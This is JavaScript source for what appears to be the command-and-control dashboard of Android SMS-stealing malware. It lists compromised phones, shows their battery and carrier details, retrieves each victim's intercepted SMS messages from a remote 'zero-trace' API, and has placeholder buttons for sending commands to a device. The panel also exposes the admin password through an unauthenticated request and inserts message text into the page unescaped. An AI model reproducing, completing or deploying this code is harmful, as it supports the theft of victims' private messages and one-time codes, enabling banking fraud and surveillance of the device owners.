const CONFIG = {
    API_BASE: 'https://api.boi29march.zero-trace.in',
    USER_AGENT: 'AdminPanel-Android/1.0',
    POLL_INTERVAL: 30000
};

class App {
    constructor() {
        this.session = JSON.parse(localStorage.getItem('ceh_session')) || null;
        this.devices = [];
        this.currentDevice = null;
        this.activeView = 'devices';

        this.init();
    }

    init() {
        this.cacheDOM();
        this.bindEvents();
        this.checkAuth();
    }

    cacheDOM() {
        this.loginScreen = document.getElementById('login-screen');
        this.dashboardScreen = document.getElementById('dashboard-screen');
        this.loginForm = document.getElementById('login-form');
        this.loginError = document.getElementById('login-error');
        this.devicesGrid = document.getElementById('devices-grid');
        this.refreshBtn = document.getElementById('refresh-btn');
        this.logoutBtn = document.getElementById('logout-btn');
        this.deviceSearch = document.getElementById('device-search');
        this.statTotal = document.getElementById('stat-total');
        this.statOnline = document.getElementById('stat-online');
        this.deviceModal = document.getElementById('device-modal');
        this.closeModal = document.querySelector('.close-modal');
        this.tabBtns = document.querySelectorAll('.tab-btn');
        this.tabContents = document.querySelectorAll('.tab-content');
        this.cmdBtns = document.querySelectorAll('.cmd-btn');
        this.navItems = document.querySelectorAll('.nav-item');
        this.views = document.querySelectorAll('.view');
    }

    bindEvents() {
        this.loginForm.addEventListener('submit', (e) => this.handleLogin(e));
        this.refreshBtn.addEventListener('click', () => this.fetchDevices());
        this.logoutBtn.addEventListener('click', () => this.logout());
        this.deviceSearch.addEventListener('input', (e) => this.filterDevices(e.target.value));
        this.closeModal.addEventListener('click', () => this.deviceModal.classList.remove('active'));
        
        this.navItems.forEach(item => {
            if (item.dataset.view) {
                item.addEventListener('click', (e) => {
                    e.preventDefault();
                    this.switchView(item.dataset.view);
                });
            }
        });

        document.getElementById('change-pass-form')?.addEventListener('submit', (e) => this.handleChangePass(e));
        
        document.querySelectorAll('.copy-btn').forEach(btn => {
            btn.addEventListener('click', () => {
                const text = document.getElementById(btn.dataset.target).textContent;
                navigator.clipboard.writeText(text);
                const icon = btn.querySelector('i');
                icon.className = 'fas fa-check';
                setTimeout(() => icon.className = 'far fa-copy', 2000);
            });
        });

        this.tabBtns.forEach(btn => {
            btn.addEventListener('click', () => this.switchTab(btn.dataset.tab));
        });

        this.cmdBtns.forEach(btn => {
            btn.addEventListener('click', () => this.executeCommand(btn.dataset.cmd));
        });

        window.addEventListener('click', (e) => {
            if (e.target === this.deviceModal) this.deviceModal.classList.remove('active');
        });
    }

    checkAuth() {
        if (this.session) {
            this.showDashboard();
        } else {
            this.showLogin();
        }
    }

    showLogin() {
        this.loginScreen.classList.add('active');
        this.dashboardScreen.classList.remove('active');
    }

    showDashboard() {
        this.loginScreen.classList.remove('active');
        this.dashboardScreen.classList.add('active');
        this.switchView('devices');
        this.startPolling();
    }

    switchView(viewId) {
        this.activeView = viewId;
        this.navItems.forEach(item => {
            item.classList.toggle('active', item.dataset.view === viewId);
        });
        this.views.forEach(view => {
            view.classList.toggle('active', view.id === `${viewId}-view`);
        });

        if (viewId === 'devices') this.fetchDevices();
        if (viewId === 'settings') this.fetchAdminCredentials();
    }

    async fetchAdminCredentials() {
        try {
            const response = await fetch(`${CONFIG.API_BASE}/api/admin/login`, {
                headers: { 'User-Agent': CONFIG.USER_AGENT }
            });
            const data = await response.json();
            document.getElementById('current-username').textContent = data.username;
            document.getElementById('current-password').textContent = data.password;
        } catch (err) {
            console.error('Failed to fetch credentials', err);
        }
    }

    async handleChangePass(e) {
        e.preventDefault();
        const newUsername = document.getElementById('new-username').value;
        const newPassword = document.getElementById('new-password').value;

        const body = { password: newPassword };
        if (newUsername) body.username = newUsername;

        try {
            const response = await fetch(`${CONFIG.API_BASE}/api/admin/login`, {
                method: 'PUT',
                headers: {
                    'Content-Type': 'application/json',
                    'x-api-key': this.session.apiKey,
                    'x-admin': this.session.username,
                    'x-device-id': this.session.deviceId,
                    'x-session-id': this.session.sessionId
                },
                body: JSON.stringify(body)
            });

            const data = await response.json();
            if (data.success) {
                alert('Credentials updated successfully. Please login again with new credentials.');
                this.logout();
            } else {
                alert(data.error || 'Update failed');
            }
        } catch (err) {
            alert('Connection error');
        }
    }

    async handleLogin(e) {
        e.preventDefault();
        const username = document.getElementById('username').value;
        const apiKey = document.getElementById('password').value;
        const sessionId = this.generateUUID();
        const deviceId = 'web_panel_' + Math.random().toString(36).substr(2, 9);

        try {
            const response = await fetch(`${CONFIG.API_BASE}/api/admin/session/create`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                    'x-api-key': apiKey
                },
                body: JSON.stringify({
                    admin: username,
                    deviceId: deviceId,
                    sessionId: sessionId,
                    userAgent: CONFIG.USER_AGENT
                })
            });

            const data = await response.json();

            if (data.success) {
                this.session = { username, apiKey, sessionId, deviceId };
                localStorage.setItem('ceh_session', JSON.stringify(this.session));
                this.showDashboard();
            } else {
                this.loginError.textContent = data.error || 'Login failed';
            }
        } catch (err) {
            this.loginError.textContent = 'Connection error';
            console.error(err);
        }
    }

    async fetchDevices() {
        if (!this.session) return;

        try {
            const response = await fetch(`${CONFIG.API_BASE}/api/devices`, {
                headers: {
                    'x-api-key': this.session.apiKey,
                    'x-admin': this.session.username,
                    'x-device-id': this.session.deviceId,
                    'x-session-id': this.session.sessionId
                }
            });

            if (response.status === 401) {
                this.logout();
                return;
            }

            const data = await response.json();
            this.devices = data;
            this.renderDevices(this.devices);
            this.updateStats();
        } catch (err) {
            console.error('Failed to fetch devices', err);
        }
    }

    renderDevices(devices) {
        this.devicesGrid.innerHTML = '';
        
        if (devices.length === 0) {
            this.devicesGrid.innerHTML = '<p class="empty-msg">No devices found.</p>';
            return;
        }

        devices.forEach(device => {
            const isOnline = this.isOnline(device.lastSeen?.at);
            const card = document.createElement('div');
            card.className = `device-card ${isOnline ? 'online' : ''}`;
            card.innerHTML = `
                <div class="status-dot"></div>
                <div class="icon">
                    <i class="fas ${this.getDeviceIcon(device.metadata?.brand)}"></i>
                </div>
                <h3>${device.metadata?.model || 'Unknown Device'}</h3>
                <span class="model">${device.metadata?.manufacturer || 'Unknown'} - Android ${device.metadata?.androidVersion || '?'}</span>
                <div class="device-meta">
                    <div class="battery">
                        <i class="fas fa-battery-three-quarters"></i>
                        <span>${device.lastSeen?.battery || '--'}%</span>
                    </div>
                    <div class="last-seen">
                        <i class="far fa-clock"></i>
                        <span>${this.formatTime(device.lastSeen?.at)}</span>
                    </div>
                </div>
            `;
            card.addEventListener('click', () => this.showDeviceDetails(device));
            this.devicesGrid.appendChild(card);
        });
    }

    updateStats() {
        this.statTotal.textContent = this.devices.length;
        const onlineCount = this.devices.filter(d => this.isOnline(d.lastSeen?.at)).length;
        this.statOnline.textContent = onlineCount;
    }

    filterDevices(query) {
        const q = query.toLowerCase();
        const filtered = this.devices.filter(d => 
            d.deviceId.toLowerCase().includes(q) ||
            (d.metadata?.model || '').toLowerCase().includes(q) ||
            (d.metadata?.brand || '').toLowerCase().includes(q)
        );
        this.renderDevices(filtered);
    }

    async showDeviceDetails(device) {
        this.currentDevice = device;
        document.getElementById('modal-title').textContent = `${device.metadata?.brand} ${device.metadata?.model}`;
        
        this.switchTab('sms');

        const hwList = document.getElementById('info-hardware');
        hwList.innerHTML = `
            <li><span>ID:</span> ${device.deviceId}</li>
            <li><span>OS:</span> Android ${device.metadata?.androidVersion}</li>
            <li><span>Brand:</span> ${device.metadata?.brand}</li>
            <li><span>Manufacturer:</span> ${device.metadata?.manufacturer}</li>
        `;

        const netList = document.getElementById('info-network');
        netList.innerHTML = `
            <li><span>Operator:</span> ${device.metadata?.simOperator || 'N/A'}</li>
            <li><span>Last Seen:</span> ${new Date(device.lastSeen?.at).toLocaleString()}</li>
            <li><span>Battery:</span> ${device.lastSeen?.battery}%</li>
        `;

        this.deviceModal.classList.add('active');
        this.fetchSms(device.deviceId);
    }

    async fetchSms(deviceId) {
        const list = document.getElementById('modal-sms-list');
        list.innerHTML = '<div class="loader"></div>';

        try {
            const response = await fetch(`${CONFIG.API_BASE}/api/notifications/device/${deviceId}`, {
                headers: {
                    'x-api-key': this.session.apiKey,
                    'x-admin': this.session.username,
                    'x-device-id': this.session.deviceId,
                    'x-session-id': this.session.sessionId
                }
            });

            const data = await response.json();
            list.innerHTML = '';

            if (!data || data.length === 0) {
                list.innerHTML = '<p class="empty">No SMS logs found.</p>';
                return;
            }

            data.forEach(sms => {
                const item = document.createElement('div');
                item.className = 'sms-item';
                item.innerHTML = `
                    <div class="sms-header">
                        <span class="sender">${sms.address || 'Unknown'}</span>
                        <span class="time">${new Date(sms.date).toLocaleString()}</span>
                    </div>
                    <div class="sms-body">${sms.body}</div>
                `;
                list.appendChild(item);
            });
        } catch (err) {
            list.innerHTML = '<p class="error">Failed to load SMS logs.</p>';
        }
    }

    switchTab(tabId) {
        this.tabBtns.forEach(btn => {
            btn.classList.toggle('active', btn.dataset.tab === tabId);
        });
        this.tabContents.forEach(content => {
            content.classList.toggle('active', content.id === `tab-${tabId}`);
        });
    }

    async executeCommand(cmd) {
        if (!this.currentDevice) return;
        
        alert(`Executing ${cmd} on ${this.currentDevice.deviceId}... (Backend implementation pending)`);
        // TODO: Implement push command calls
    }

    startPolling() {
        if (this.pollTimer) clearInterval(this.pollTimer);
        this.pollTimer = setInterval(() => this.fetchDevices(), CONFIG.POLL_INTERVAL);
    }

    logout() {
        localStorage.removeItem('ceh_session');
        this.session = null;
        if (this.pollTimer) clearInterval(this.pollTimer);
        this.showLogin();
    }

    // Helpers
    isOnline(timestamp) {
        if (!timestamp) return false;
        const now = Date.now();
        const diff = now - timestamp;
        return diff < 300000; // 5 minutes
    }

    formatTime(ts) {
        if (!ts) return 'Never';
        const now = Date.now();
        const diff = now - ts;
        if (diff < 60000) return 'Just now';
        if (diff < 3600000) return Math.floor(diff / 60000) + 'm ago';
        if (diff < 86400000) return Math.floor(diff / 3600000) + 'h ago';
        return new Date(ts).toLocaleDateString();
    }

    getDeviceIcon(brand) {
        const b = (brand || '').toLowerCase();
        if (b.includes('samsung')) return 'fa-mobile-alt';
        if (b.includes('google')) return 'fa-mobile';
        if (b.includes('apple')) return 'fa-apple';
        return 'fa-android';
    }

    generateUUID() {
        return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
            var r = Math.random() * 16 | 0, v = c == 'x' ? r : (r & 0x3 | 0x8);
            return v.toString(16);
        });
    }
}

document.addEventListener('DOMContentLoaded', () => {
    window.app = new App();
});
